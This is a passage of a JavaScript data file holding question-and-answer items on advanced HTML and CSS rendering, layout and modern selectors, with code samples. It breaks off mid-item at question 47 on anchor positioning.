export const QUESTIONS = [
  {
    id: "html-css-hard-001",
    number: 1,
    topic: "Critical Rendering Path",
    question: "Walk through every stage of the browser Critical Rendering Path (CRP) from raw HTML/CSS bytes to pixels on screen.",
    answer: "The browser executes six core steps: 1) Parse HTML bytes into tokens and build the DOM tree; 2) Parse CSS bytes into the CSSOM tree (both render-blocking); 3) Combine visible DOM nodes with computed CSSOM rules into the Render Tree (omitting `display: none`, `<head>`, and `<script>`); 4) Run Layout (Reflow) to compute exact box geometry and coordinates; 5) Run Paint to record draw calls (text, colors, borders, shadows) into paint layers; 6) Composite layers on the GPU to produce the final frame.",
    keyTakeaway: "Optimize CRP by minimizing render-blocking CSS, avoiding DOM bloat, and keeping animations in the Composite stage."
  },
  {
    id: "html-css-hard-002",
    number: 2,
    topic: "Critical Rendering Path",
    question: "Why is CSS considered both render-blocking AND script-blocking?",
    answer: "Browsers will not paint pixels until CSSOM is built to prevent unstyled content flashes (FOUC). Furthermore, because an inline or synchronous `<script>` might call `getComputedStyle()` or read layout metrics, the browser pauses executing any `<script>` appearing after a `<link rel=\"stylesheet\">` until that stylesheet finishes downloading and parsing.",
    code: `<!-- Parser halts script execution until styles.css is downloaded & parsed -->
<link rel="stylesheet" href="/styles.css" />
<script>
  console.log(getComputedStyle(document.body).backgroundColor);
</script>`,
    language: "html",
    keyTakeaway: "Place `<script defer>` or move blocking scripts appropriately, and split non-critical CSS with media attributes so scripts aren't stalled behind large stylesheets."
  },
  {
    id: "html-css-hard-003",
    number: 3,
    topic: "Critical Rendering Path",
    question: "How does the browser's Preload Scanner work when the main HTML parser is blocked?",
    answer: "When a synchronous `<script>` pauses main-thread HTML parsing, a secondary lightweight speculative parser—the Preload Scanner—scans ahead through raw HTML bytes for `<link>`, `<img>`, `<script>`, and `<video>` URLs and queues their network downloads immediately in parallel. Resources injected dynamically via JavaScript (`document.createElement('img')`) cannot be seen by the Preload Scanner, delaying discovery.",
    keyTakeaway: "Keep critical LCP images and fonts discoverable in static HTML rather than hidden inside JS bundles or CSS `url()`."
  },
  {
    id: "html-css-hard-004",
    number: 4,
    topic: "Critical Rendering Path",
    question: "Contrast Reflow (Layout), Repaint, and Composite-only style changes in the rendering pipeline.",
    answer: "Changing geometry properties (`width`, `height`, `margin`, `top`, `font-size`) triggers **Layout (Reflow)**, which cascades down to **Paint** and **Composite**—the most expensive path. Changing visual-only properties (`color`, `background-color`, `box-shadow`, `visibility`) skips Layout and triggers **Paint + Composite**. Changing GPU-composited properties (`transform`, `opacity`, and sometimes `filter`) skips both Layout and Paint, running purely in **Composite**.",
    keyTakeaway: "Prefer `transform` and `opacity` for continuous animations so the pipeline skips Layout and Paint on every frame."
  },
  {
    id: "html-css-hard-005",
    number: 5,
    topic: "Critical Rendering Path",
    question: "What is Layout Thrashing (Forced Synchronous Layout) and how do you eliminate it?",
    answer: "Normally browsers batch DOM style mutations and defer Layout until the end of the frame. Reading a geometric property (`offsetWidth`, `getBoundingClientRect()`, `scrollTop`) immediately *after* mutating styles forces the browser to run a synchronous Layout mid-JavaScript turn. Repeating write-then-read inside a loop ('layout thrashing') collapses frame rates. Fix it by batching all DOM reads first, then performing all DOM writes (or using `requestAnimationFrame`).",
    code: `// Bad: write -> read -> write -> read forces layout per iteration
// Good: read all measurements first, then batch writes
const widths = cards.map((card) => card.offsetWidth);
cards.forEach((card, i) => {
  card.style.height = \`\${widths[i] * 0.75}px\`;
});`,
    language: "javascript",
    keyTakeaway: "Never interleave DOM style writes and layout-property reads inside loops—batch reads before writes."
  },
  {
    id: "html-css-hard-006",
    number: 6,
    topic: "Critical Rendering Path",
    question: "How does `will-change` work, and what happens if you overuse `will-change: transform` globally?",
    answer: "`will-change: transform` hints to the browser to promote an element onto its own GPU compositor layer ahead of time so animations start without first-frame texture upload jank. However, each promoted layer allocates dedicated GPU VRAM texture memory and increases composite overhead. Applying `will-change` to hundreds of elements (`* { will-change: transform; }`) exhausts GPU memory and degrades performance. Add it right before interaction (e.g., on `:hover` of a parent) or strictly to actively animating elements.",
    code: `.card-wrapper:hover .card {
  will-change: transform;
}
.card:hover {
  transform: scale(1.03);
}`,
    language: "css",
    keyTakeaway: "Treat `will-change` as a temporary, surgical optimization—never a permanent global rule."
  },
  {
    id: "html-css-hard-007",
    number: 7,
    topic: "Critical Rendering Path",
    question: "What is 'implicit compositing' (layer explosion) and how can an innocent animated spinner cause it?",
    answer: "If an element is promoted to its own GPU compositor layer (via `transform` animation or `will-change`), any other element that paints *on top of* it in stacking order must also be promoted to its own composite layer so the compositor can blend them correctly. A low `z-index` animated background spinner behind 50 overlapping cards can accidentally promote all 50 cards into GPU textures ('layer explosion').",
    keyTakeaway: "Give animated/composited elements higher `z-index` or isolate them so they don't sit underneath dozens of overlapping DOM nodes."
  },
  {
    id: "html-css-hard-008",
    number: 8,
    topic: "Critical Rendering Path",
    question: "How do `content-visibility: auto` and `contain-intrinsic-size` dramatically speed up long pages?",
    answer: "`content-visibility: auto` instructs the browser to skip Layout and Paint work completely for off-screen subtrees until they approach the viewport. Because skipping layout makes an element's height `0px` (causing scrollbar jumping), pairing it with `contain-intrinsic-size: auto 500px` supplies an estimated placeholder size that updates and caches once actually rendered.",
    code: `.feed-section {
  content-visibility: auto;
  contain-intrinsic-size: auto 600px;
}`,
    language: "css",
    keyTakeaway: "`content-visibility: auto` + `contain-intrinsic-size` gives near-virtualized rendering speed with pure CSS."
  },
  {
    id: "html-css-hard-009",
    number: 9,
    topic: "Critical Rendering Path",
    question: "Explain the CSS `contain` property (`layout`, `paint`, `size`, `style`, `content`, `strict`).",
    answer: "`contain` isolates a subtree so browser style/layout recalculations don't leak outward. `layout` guarantees internal changes can't affect external geometry (and establishes a containing block/BFC). `paint` clips descendants to the box and prevents painting outside it. `size` tells the browser the box's size doesn't depend on children. `content` = `layout paint style`; `strict` = `size layout paint style`.",
    code: `.widget-card {
  contain: content;
}`,
    language: "css",
    keyTakeaway: "`contain: content` bounds layout and paint invalidation to a component without collapsing its intrinsic height."
  },
  {
    id: "html-css-hard-010",
    number: 10,
    topic: "Critical Rendering Path",
    question: "What are the primary HTML/CSS causes of Cumulative Layout Shift (CLS), and how do you prevent each?",
    answer: "CLS measures unexpected visual shifts during page lifecycle. Top causes: 1) Images/videos without `width`/`height` or `aspect-ratio` -> always specify intrinsic dimensions; 2) Ads, embeds, or async banners injected above existing content -> reserve space with `min-height` or skeletons; 3) Web fonts swapping with mismatched metrics -> use `font-display: optional` or metric overrides (`size-adjust`); 4) Animations using `top`/`margin` instead of `transform`.",
    keyTakeaway: "Reserve explicit geometry for media/embeds, animate with `transform`, and align fallback font metrics to keep CLS < 0.1."
  },
  {
    id: "html-css-hard-011",
    number: 11,
    topic: "Critical Rendering Path",
    question: "How do you optimize HTML and CSS specifically for Largest Contentful Paint (LCP)?",
    answer: "Identify the LCP element (usually the hero `<img>` or headline). Ensure: 1) The image URL is in initial SSR HTML (never lazy-loaded or delayed behind client JS fetch or CSS `background-image`); 2) Add `fetchpriority=\"high\"` (and `<link rel=\"preload\" as=\"image\">` if discovered late); 3) Inline minimal critical CSS or minimize render-blocking stylesheets; 4) Serve modern AVIF/WebP via `<picture>` or `srcset`.",
    code: `<img
  src="/hero.avif"
  fetchpriority="high"
  decoding="sync"
  width="1200"
  height="630"
  alt="Platform overview"
/>`,
    language: "html",
    keyTakeaway: "Make the LCP resource immediately discoverable in HTML, prioritize it with `fetchpriority=\"high\"`, and eliminate render-blocking bottlenecks."
  },
  {
    id: "html-css-hard-012",
    number: 12,
    topic: "Critical Rendering Path",
    question: "How do CSS and DOM structure affect Interaction to Next Paint (INP)?",
    answer: "INP measures latency from user input through event callbacks and the *next painted frame*. Massive DOM trees (`> 1,500` nodes), deeply nested wildcard/descendant selectors, and layout-invalidating class toggles on `<body>` force long Style Recalculation + Layout phases during clicks. Reduce DOM size, apply `content-visibility: auto` to off-screen sections, and avoid mutating high-level ancestor classes on interactions.",
    keyTakeaway: "Keep DOM size lean and isolate style/layout scopes so interactive clicks present the next frame under 200ms."
  },
  {
    id: "html-css-hard-013",
    number: 13,
    topic: "Critical Rendering Path",
    question: "What are the tradeoffs of inlining Critical CSS in `<head>` vs loading external cached stylesheets?",
    answer: "Inlining above-the-fold Critical CSS inside `<style>` eliminates an extra network round-trip before First Paint. However, inlined CSS cannot be HTTP-cached separately across navigations (increasing HTML bytes on repeat visits) and risks delaying HTML streaming if oversized. Keep inline Critical CSS tiny (under ~14KB gzipped) and load full route CSS via `<link rel=\"stylesheet\">`.",
    keyTakeaway: "Inline only minimal above-the-fold styles (< ~14KB compressed) when First Paint on cold visits is paramount."
  },
  {
    id: "html-css-hard-014",
    number: 14,
    topic: "Critical Rendering Path",
    question: "How does `<link rel=\"stylesheet\" href=\"...\" media=\"print\" onload=\"this.media='all'\">` load non-critical CSS asynchronously?",
    answer: "The browser still downloads stylesheets whose `media` query doesn't match (`print`), but at low priority and *without* blocking initial rendering. Once loaded, `onload=\"this.media='all'\"` activates the stylesheet for screen rendering (pair with `<noscript><link rel=\"stylesheet\"></noscript>` for no-JS resilience).",
    code: `<link rel="stylesheet" href="/below-fold.css" media="print" onload="this.media='all'" />
<noscript><link rel="stylesheet" href="/below-fold.css" /></noscript>`,
    language: "html",
    keyTakeaway: "Use the `media=\"print\"` + `onload` pattern only for truly non-critical below-the-fold styles to avoid FOUC."
  },
  {
    id: "html-css-hard-015",
    number: 15,
    topic: "Critical Rendering Path",
    question: "How do `@font-face` metric override descriptors (`size-adjust`, `ascent-override`, `descent-override`) prevent CLS during font swaps?",
    answer: "When `font-display: swap` swaps from a system fallback font (like Arial) to a web font (like Inter) with different glyph widths or line heights, text reflows and shifts layout. Creating a metric-adjusted fallback `@font-face` using `size-adjust`, `ascent-override`, `descent-override`, and `line-gap-override` aligns fallback glyph box dimensions to match the web font almost pixel-for-pixel.",
    code: `@font-face {
  font-family: "Inter-Fallback";
  src: local("Arial");
  size-adjust: 107%;
  ascent-override: 90%;
  descent-override: 22%;
  line-gap-override: 0%;
}`,
    language: "css",
    keyTakeaway: "Use `size-adjust` and ascent/descent overrides on `local()` fallback `@font-face` rules (as Next.js `next/font` automates) to eliminate swap CLS."
  },
  {
    id: "html-css-hard-016",
    number: 16,
    topic: "Critical Rendering Path",
    question: "How does `unicode-range` inside `@font-face` reduce font payload size?",
    answer: "`unicode-range` specifies which character code points a `@font-face` file covers (e.g., Latin `U+0000-00FF` vs Cyrillic or CJK subsets). The browser only downloads a given `.woff2` subset file if the page's actual DOM text contains at least one character matching that range.",
    code: `@font-face {
  font-family: "Inter";
  src: url("/fonts/inter-latin.woff2") format("woff2");
  unicode-range: U+0000-00FF, U+0131, U+0152-0153;
}`,
    language: "css",
    keyTakeaway: "Split multilingual fonts with `unicode-range` so users only download glyph subsets actually rendered on the page."
  },
  {
    id: "html-css-hard-017",
    number: 17,
    topic: "Critical Rendering Path",
    question: "What problem does `await img.decode()` solve before inserting dynamic images into the DOM?",
    answer: "Even after an image finishes downloading, decoding compressed JPEG/AVIF bytes into an uncompressed GPU bitmap on the main thread can cause a frame stutter when attached to the live DOM. Calling `await img.decode()` decodes the bitmap asynchronously off-frame so the image paints smoothly the instant it is appended.",
    code: `const img = new Image();
img.src = "/gallery/photo-4k.jpg";
await img.decode();
gallery.appendChild(img);`,
    language: "javascript",
    keyTakeaway: "Use `img.decode()` before mounting large JS-loaded images (like lightbox previews) to prevent decode jank."
  },
  {
    id: "html-css-hard-018",
    number: 18,
    topic: "Critical Rendering Path",
    question: "Why do browsers match CSS selectors right-to-left, and what selectors actually hurt style recalculation today?",
    answer: "Starting from a candidate DOM element and matching the rightmost 'key selector' first lets the engine reject non-matching rules immediately without scanning thousands of ancestors. Modern engines also use Bloom filters and invalidation sets, so deep descendant selectors aren't as slow as in 2010—however, universal key selectors (`.card *`), slow `:has()` on broad roots, and excessive sibling combinators (`~`) on large flat lists still trigger expensive style recalculations.",
    keyTakeaway: "Browsers read selectors right-to-left; keep the rightmost key selector specific (like a class) rather than `*`."
  },
  {
    id: "html-css-hard-019",
    number: 19,
    topic: "Formatting & Stacking Contexts",
    question: "What is a Block Formatting Context (BFC), and what CSS declarations establish one?",
    answer: "A BFC is an isolated mini-layout region where block boxes lay out vertically and float interactions are contained. A new BFC is created by: the root `<html>`, `display: flow-root`, `overflow` other than `visible`/`clip` (`auto`, `hidden`, `scroll`), `position: absolute` or `fixed`, `float` other than `none`, `display: inline-block` / `table-cell`, `contain: layout|paint|content`, and flex/grid containers (technically FFC/GFC).",
    keyTakeaway: "A BFC isolates floats and vertical margins from leaking across its boundary."
  },
  {
    id: "html-css-hard-020",
    number: 20,
    topic: "Formatting & Stacking Contexts",
    question: "Name three concrete layout problems solved by establishing a Block Formatting Context (BFC).",
    answer: "1) **Preventing parent-child margin collapse**: a child's `margin-top` stays inside the BFC parent instead of collapsing through to push the parent down; 2) **Containing floated children**: a BFC parent expands its height to wrap floated children without clearfix hacks; 3) **Stopping text wrapping under a float**: a BFC sibling next to a floated avatar forms a clean side-by-side column without sliding underneath.",
    keyTakeaway: "BFCs contain floats, stop sibling overlap around floats, and block parent-child margin collapse."
  },
  {
    id: "html-css-hard-021",
    number: 21,
    topic: "Formatting & Stacking Contexts",
    question: "Why is `display: flow-root` superior to `overflow: hidden` when creating a BFC?",
    answer: "Historically developers used `overflow: hidden` to force a BFC, which had the unwanted side effect of clipping `box-shadow`s, dropdown menus, or `position: sticky` descendants. `display: flow-root` was designed purely to establish a BFC with zero overflow clipping or scrolling side effects.",
    code: `.media-body {
  display: flow-root; /* Creates clean BFC without clipping shadows or sticky children */
}`,
    language: "css",
    keyTakeaway: "Use `display: flow-root` whenever you specifically want a BFC without `overflow` clipping."
  },
  {
    id: "html-css-hard-022",
    number: 22,
    topic: "Formatting & Stacking Contexts",
    question: "Why does an `<img>` inside a `<div>` often show an unexpected 3–4px gap underneath it?",
    answer: "`<img>` is an inline replaced element defaulting to `vertical-align: baseline`. The browser reserves space below the baseline inside the line box for lowercase letter descenders (`g`, `j`, `p`, `y`)—the 'strut'—creating a small gap under the image. Fix it by setting `display: block` on `<img>`, or `vertical-align: middle | bottom`, or `line-height: 0` on the wrapper.",
    code: `img {
  display: block;
  max-width: 100%;
}`,
    language: "css",
    keyTakeaway: "Setting `display: block` (or `vertical-align: middle`) on `<img>` eliminates the inline baseline descender gap."
  },
  {
    id: "html-css-hard-023",
    number: 23,
    topic: "Formatting & Stacking Contexts",
    question: "What creates a CSS Stacking Context besides `position` + `z-index`?",
    answer: "Many properties silently create a new stacking context even without `z-index`: `opacity < 1`, any `transform` other than `none`, `filter` or `backdrop-filter` other than `none`, `isolation: isolate`, `mix-blend-mode` other than `normal`, `clip-path`, `perspective`, `will-change` naming a stacking-context property, `contain: layout | paint | strict | content`, and `position: fixed` or `sticky`. Also, flex/grid items with non-`auto` `z-index` create one without `position`.",
    keyTakeaway: "Properties like `opacity: 0.99` or `transform: translateZ(0)` silently create a stacking context, trapping child `z-index` values."
  },
  {
    id: "html-css-hard-024",
    number: 24,
    topic: "Formatting & Stacking Contexts",
    question: "Why can an element with `z-index: 9999` still appear *behind* an element with `z-index: 2`?",
    answer: "`z-index` is never global across the entire page; it only compares siblings *within the same stacking context*. If a modal with `z-index: 9999` lives inside a `<header>` stacking context that has `z-index: 1`, the entire `<header>` subtree is flattened at level `1` and painted behind a sibling `<main>` stacking context with `z-index: 2`.",
    code: `.header { position: relative; z-index: 1; }
.header .dropdown { position: absolute; z-index: 9999; } /* Trapped inside level 1! */
.hero   { position: relative; z-index: 2; } /* Paints ABOVE .dropdown */`,
    language: "css",
    keyTakeaway: "Stacking contexts are atomic: a child's `z-index: 9999` can never escape its parent stacking context's rank."
  },
  {
    id: "html-css-hard-025",
    number: 25,
    topic: "Formatting & Stacking Contexts",
    question: "What is the browser's Top Layer and how does it bypass `z-index` battles completely?",
    answer: "The Top Layer is a special rendering layer above the root document stacking context managed directly by the browser for `<dialog>.showModal()`, Popover API elements (`[popover]`), and Fullscreen elements. Elements promoted to the Top Layer always render above every `z-index` value (even `z-index: 2147483647`), unaffected by parent `overflow: hidden` or `transform`.",
    keyTakeaway: "Use `<dialog>.showModal()` or the Popover API (`popover`) to render overlays in the Top Layer without z-index wars or React portals."
  },
  {
    id: "html-css-hard-026",
    number: 26,
    topic: "Formatting & Stacking Contexts",
    question: "Why does adding `transform: translateX(0)` or `filter: blur(0)` on an ancestor break `position: fixed` descendants?",
    answer: "Per the CSS Transforms/Filter/Containment specs, any element with `transform`, `perspective`, `filter`, `backdrop-filter`, or `contain: layout|paint` (other than `none`) becomes the **containing block** for all positioned descendants—including `position: fixed`. As a result, the `fixed` child pins to that ancestor instead of the viewport.",
    keyTakeaway: "Never put `transform` or `filter` on `<body>`, page wrappers, or route-transition containers that wrap `position: fixed` navbars or modals."
  },
  {
    id: "html-css-hard-027",
    number: 27,
    topic: "Formatting & Stacking Contexts",
    question: "What do percentage values on `padding-top` and `margin-bottom` resolve against?",
    answer: "In normal CSS block layout, percentage values for `margin-top`, `margin-bottom`, `padding-top`, and `padding-bottom` resolve against the **width** (inline size) of the element's containing block—not its height! (In Flexbox and Grid, percentage vertical margins/paddings vary by browser/spec, though modern engines often resolve against inline width too; this quirk powered the classic `padding-bottom: 56.25%` 16:9 aspect-ratio hack.)",
    keyTakeaway: "Vertical percentage `padding`/`margin` resolves relative to containing block *width*, not height."
  },
  {
    id: "html-css-hard-028",
    number: 28,
    topic: "Formatting & Stacking Contexts",
    question: "What is the exact 7-step CSS paint order within a single stacking context?",
    answer: "From back to front: 1) Root element's background & borders; 2) Descendant stacking contexts with negative `z-index` (most negative first); 3) Normal-flow non-positioned blocks; 4) Non-positioned floats; 5) Inline-level content (text, inline-blocks); 6) Positioned descendants with `z-index: auto` or `0` (and unpositioned opacity/transform layers); 7) Descendant stacking contexts with positive `z-index` (lowest to highest).",
    keyTakeaway: "Inline text paints *above* normal-flow blocks and floats, while negative `z-index` children paint behind the parent's content (but above the stacking context root's background)."
  },
  {
    id: "html-css-hard-029",
    number: 29,
    topic: "Formatting & Stacking Contexts",
    question: "Why does `position: sticky` silently stop sticking in common real-world layouts?",
    answer: "Three classic culprits: 1) Any ancestor between the sticky element and its scrollport has `overflow: hidden`, `auto`, or `scroll` (making that ancestor the scrollport instead of `window`, or having no scroll height); 2) The sticky element's parent container is only as tall as the sticky element itself (e.g., a flex/grid column defaulting to `align-items: stretch`—fix with `align-self: flex-start`); 3) Missing threshold offset (`top`, `bottom`, `left`, or `right`).",
    code: `.sidebar-sticky {
  position: sticky;
  top: 1.5rem;
  align-self: start; /* Crucial inside Flex/Grid rows so it doesn't stretch to full row height */
}`,
    language: "css",
    keyTakeaway: "When `position: sticky` fails, check ancestor `overflow` values and add `align-self: start` if inside Flex/Grid."
  },
  {
    id: "html-css-hard-030",
    number: 30,
    topic: "Formatting & Stacking Contexts",
    question: "How does `overflow: clip` differ from `overflow: hidden`?",
    answer: "`overflow: hidden` still creates a programmatic scroll container (meaning `element.scrollTop` works and it breaks `position: sticky` on descendants). `overflow: clip` visually clips overflowing pixels *without* creating a scroll container or BFC—allowing `position: sticky` inside to keep working and supporting `overflow-clip-margin` to let box-shadows breathe.",
    code: `.section {
  overflow-x: clip; /* Clips horizontal decorative blobs without breaking sticky children! */
}`,
    language: "css",
    keyTakeaway: "Use `overflow-x: clip` instead of `overflow-x: hidden` on page wrappers so `position: sticky` keeps working."
  },
  {
    id: "html-css-hard-031",
    number: 31,
    topic: "Formatting & Stacking Contexts",
    question: "How does `scrollbar-gutter: stable` prevent horizontal page jitter?",
    answer: "When navigating between a short page (no scrollbar) and a tall page (classic ~15px scrollbar), or opening a modal that toggles `overflow: hidden` on `<body>`, centered layouts shift sideways by half the scrollbar width. `scrollbar-gutter: stable` reserves scrollbar space consistently on `html` whether a scrollbar is currently active or not.",
    code: `html {
  scrollbar-gutter: stable;
}`,
    language: "css",
    keyTakeaway: "Add `scrollbar-gutter: stable` to `html` to eliminate horizontal jitter when modals lock body scroll."
  },
  {
    id: "html-css-hard-032",
    number: 32,
    topic: "Formatting & Stacking Contexts",
    question: "What does `display: contents` do, and what accessibility hazard did it historically introduce?",
    answer: "`display: contents` makes an element generate no layout box of its own—its children act visually as direct children of its grandparent (letting wrapper `<div>`s participate cleanly in Flex/Grid). Historically, browsers stripped the element from the accessibility tree too (breaking `display: contents` on `<button>`, `<table>`, or `<ul>`), though modern browsers have largely fixed semantic retention—still avoid it on interactive or landmark/table elements without testing.",
    keyTakeaway: "`display: contents` promotes children into a parent Flex/Grid context, but avoid using it on interactive semantics or tables."
  },
  {
    id: "html-css-hard-033",
    number: 33,
    topic: "Formatting & Stacking Contexts",
    question: "How do `vertical-align: middle` vs `baseline` vs `top` behave on inline-block and table-cell elements?",
    answer: "On inline/inline-block elements, `vertical-align` aligns the box relative to its surrounding *line box* (not the outer parent `<div>`!). `baseline` aligns the element's last text baseline (or bottom margin edge if empty) with the parent's baseline. On `display: table-cell` elements, `vertical-align: middle` aligns cell contents vertically inside the cell.",
    keyTakeaway: "`vertical-align` does not vertically center normal block children—it aligns inline boxes within a line box or content inside `table-cell`s."
  },
  {
    id: "html-css-hard-034",
    number: 34,
    topic: "Formatting & Stacking Contexts",
    question: "Why can `margin: auto` vertically center a child inside Flexbox or Grid when it fails in normal block flow?",
    answer: "In normal block flow, vertical `auto` margins compute to `0px` per the CSS2 box model spec. In Flexbox and Grid formatting contexts, both horizontal and vertical `auto` margins absorb all positive free space along their axis, centering the item vertically and horizontally.",
    keyTakeaway: "Vertical `margin: auto` resolves to `0` in block flow, but genuinely centers items in Flex and Grid containers."
  },
  {
    id: "html-css-hard-035",
    number: 35,
    topic: "Modern CSS & Selectors",
    question: "How do CSS Container Queries (`@container`) differ from `@media` queries?",
    answer: "`@media` queries check the global browser *viewport* width. Container Queries (`container-type: inline-size`) let a component query the rendered width of its *own parent container*. A single `.card` component placed inside a narrow sidebar renders compactly while the exact same `.card` inside a wide main column switches to a horizontal layout—truly portable component responsiveness.",
    code: `.card-slot {
  container-type: inline-size;
  container-name: card;
}
@container card (width >= 420px) {
  .card { display: grid; grid-template-columns: 160px 1fr; }
}`,
    language: "css",
    keyTakeaway: "Use `@media` for macro page layout and `@container` for self-contained component responsiveness."
  },
  {
    id: "html-css-hard-036",
    number: 36,
    topic: "Modern CSS & Selectors",
    question: "Why should you prefer `container-type: inline-size` over `container-type: size`?",
    answer: "Querying a container requires size containment so child styles don't cause infinite resize loops (child changes width -> triggers container query -> changes child width). `container-type: size` locks *both* width and height containment, causing containers without an explicit `height` to collapse to `0px`! `inline-size` only contains width (determined by parent/grid), allowing height to grow naturally with content.",
    keyTakeaway: "Almost always use `container-type: inline-size`; `container-type: size` collapses auto-height containers to zero."
  },
  {
    id: "html-css-hard-037",
    number: 37,
    topic: "Modern CSS & Selectors",
    question: "What are Container Query length units (`cqw`, `cqi`, `cqmin`), and how do they improve component typography?",
    answer: "`1cqi` equals 1% of the nearest query container's inline size (`1cqw` for physical width, `1cqh` for height). Unlike `vw` (tied to the whole viewport), `font-size: clamp(1rem, 4cqi, 2rem)` scales a card's heading proportionally to the *card's* own container width.",
    code: `.card-title {
  font-size: clamp(1.125rem, 1rem + 2cqi, 1.75rem);
}`,
    language: "css",
    keyTakeaway: "`cqi`/`cqw` units scale component typography and padding relative to the container rather than the viewport."
  },
  {
    id: "html-css-hard-038",
    number: 38,
    topic: "Modern CSS & Selectors",
    question: "How do CSS Container Style Queries (`@container style(...)`) work?",
    answer: "Style queries match the computed value of a custom property on an ancestor container (`@container style(--theme: dark)`), allowing multiple properties on child elements to toggle cohesively from a single CSS variable without extra modifier classes.",
    code: `.callout { --tone: info; }
.callout[data-tone="warning"] { --tone: warning; }

@container style(--tone: warning) {
  .callout-icon { color: #d97706; }
  .callout-body { border-color: #fcd34d; }
}`,
    language: "css",
    keyTakeaway: "Style queries turn a single CSS variable into a multi-property conditional hook for descendants (every element is a style container by default)."
  },
  {
    id: "html-css-hard-039",
    number: 39,
    topic: "Modern CSS & Selectors",
    question: "What problem does CSS Subgrid (`grid-template-rows: subgrid`) solve?",
    answer: "Normally, a nested element inside a Grid card starts its own independent grid tracks, so a 3-line title in Card A misaligns Card B's body and footer. Setting `grid-row: span 3; display: grid; grid-template-rows: subgrid;` makes Card A and Card B share the *outer* parent grid's row tracks, keeping titles, bodies, and footers horizontally aligned across every card in the row.",
    code: `.cards {
  display: grid;
  grid-template-columns: repeat(3, 1fr);
  gap: 1.5rem;
}
.card {
  display: grid;
  grid-row: span 3;
  grid-template-rows: subgrid;
  row-gap: 0.75rem; /* Overrides inherited parent row-gap */
}`,
    language: "css",
    keyTakeaway: "Subgrid lets nested card internals participate in the parent grid's track sizing so sibling cards align across rows."
  },
  {
    id: "html-css-hard-040",
    number: 40,
    topic: "Modern CSS & Selectors",
    question: "How does `gap` behave in a Subgrid container if you don't override it?",
    answer: "A subgrid automatically inherits the `row-gap` / `column-gap` of its parent grid on the subgridded axis. If the parent grid has `gap: 2rem` between cards, the subgridded internal rows inside a card will also inherit a `2rem` gap unless you explicitly override `row-gap` (or `gap`) on the subgrid container.",
    keyTakeaway: "Remember to explicitly reset `row-gap` on subgrid cards if your internal card spacing differs from the outer grid gap."
  },
  {
    id: "html-css-hard-041",
    number: 41,
    topic: "Modern CSS & Selectors",
    question: "How does the `:has()` relational pseudo-class act as a CSS 'parent' and 'previous-sibling' selector?",
    answer: "`:has()` matches an element if *any* relative selector passed inside it matches relative to that element. For example, `.card:has(img)` styles cards containing images, `form:has(:user-invalid)` styles a form with invalid fields, and `h2:has(+ p)` acts as a previous-sibling selector styling an `<h2>` only when immediately followed by a `<p>`.",
    code: `.form-group:has(input:required) label::after {
  content: " *";
  color: #dc2626;
}
body:has(dialog[open]) {
  overflow: hidden;
}`,
    language: "css",
    keyTakeaway: "`:has()` unlocks parent selection, previous-sibling selection, and document-wide state hooks (`body:has(...)`) in pure CSS."
  },
  {
    id: "html-css-hard-042",
    number: 42,
    topic: "Modern CSS & Selectors",
    question: "What are the syntax rules and performance best practices for `:has()`?",
    answer: "`:has()` cannot be nested inside another `:has()` (`a:has(b:has(c))` is invalid), and pseudo-elements (`::before`) are disallowed inside `:has()`. Like `:is()`, `:has()` adopts the specificity of its highest-specificity inner selector. For performance, avoid broad `:has()` checks on `html`/`body` paired with universal selectors (`body:has(*:hover)`), and scope the anchor selector tightly (`.card:has(> img)`).",
    keyTakeaway: "Keep `:has()` anchors specific and use child combinators (`:has(> .badge)`) instead of broad descendant scans."
  },
  {
    id: "html-css-hard-043",
    number: 43,
    topic: "Modern CSS & Selectors",
    question: "How does Native CSS Nesting work, and what specificity trap does `&` create?",
    answer: "Modern CSS natively supports nesting selectors inside rule blocks (`ul { & li { ... } }`, and modern engines allow bare element tags without `&` too). Crucially, `&` desugars identically to `:is(parent-selector)`—meaning if a parent rule is `#nav, .nav`, `&` adopts the highest specificity `(1, 0, 0)` of `#nav` even for `.nav` descendants!",
    code: `.card {
  padding: 1rem;
  & > h3 { margin-top: 0; }
  @media (width >= 768px) {
    padding: 1.5rem;
  }
}`,
    language: "css",
    keyTakeaway: "In native CSS nesting, `&` behaves like `:is(...)` and takes the highest specificity of a comma-separated parent selector list."
  },
  {
    id: "html-css-hard-044",
    number: 44,
    topic: "Modern CSS & Selectors",
    question: "How does `@scope` solve 'donut scoping' and proximity precedence?",
    answer: "`@scope (.card) to (.card-slot)` styles elements inside `.card` while stopping at `.card-slot` ('donut scope'), preventing parent styles from bleeding into nested child components. Additionally, when two `@scope` rules have equal specificity, the rule whose scope root is *closer* in DOM ancestry wins regardless of source order!",
    code: `@scope (.card) to (.nested-widget) {
  p { color: #334155; }
}`,
    language: "css",
    keyTakeaway: "`@scope (<root>) to (<limit>)` creates true lower-boundary encapsulation and resolves ties by DOM proximity."
  },
  {
    id: "html-css-hard-045",
    number: 45,
    topic: "Modern CSS & Selectors",
    question: "How does `@property` (Houdini Properties & Values) let you animate CSS gradients?",
    answer: "By default, CSS treats custom properties like `--angle` as untyped token strings, so browsers cannot interpolate them inside `linear-gradient(var(--angle), ...)`. Registering `@property --angle { syntax: '<angle>'; inherits: false; initial-value: 0deg; }` gives the browser type information so `--angle` transitions smoothly at 60fps.",
    code: `@property --angle {
  syntax: "<angle>";
  inherits: false;
  initial-value: 0deg;
}
.glow-border {
  background: conic-gradient(from var(--angle), #3b82f6, #ec4899, #3b82f6);
  transition: --angle 1s linear;
}
.glow-border:hover { --angle: 360deg; }`,
    language: "css",
    keyTakeaway: "`@property` types custom properties (`<color>`, `<length>`, `<angle>`) so CSS can interpolate them inside gradients and transforms."
  },
  {
    id: "html-css-hard-046",
    number: 46,
    topic: "Modern CSS & Selectors",
    question: "How do `@starting-style` and `transition-behavior: allow-discrete` animate `display: none` entries and exits?",
    answer: "Normally, transitioning from `display: none` fails because no initial computed style exists on the first frame. `@starting-style` defines the pre-render 'before-open' values (e.g., `opacity: 0; transform: translateY(8px);`) when an element transitions from `display: none` (like `<dialog>[open]` or `[popover]:popover-open`). Pairing `transition-behavior: allow-discrete` delays switching back to `display: none` until the exit transition finishes.",
    code: `dialog[open] {
  opacity: 1;
  transition: opacity 250ms ease, display 250ms allow-discrete;
  @starting-style { opacity: 0; }
}`,
    language: "css",
    keyTakeaway: "`@starting-style` enables pure CSS entry transitions from `display: none`, while `allow-discrete` preserves exit transitions."
  },
  {
    id: "html-css-hard-047",
    number: 47,
    topic: "Modern CSS & Selectors",
    question: "What problem does CSS Anchor Positioning (`anchor-name`, `position-anchor`, `position-area`) solve?",
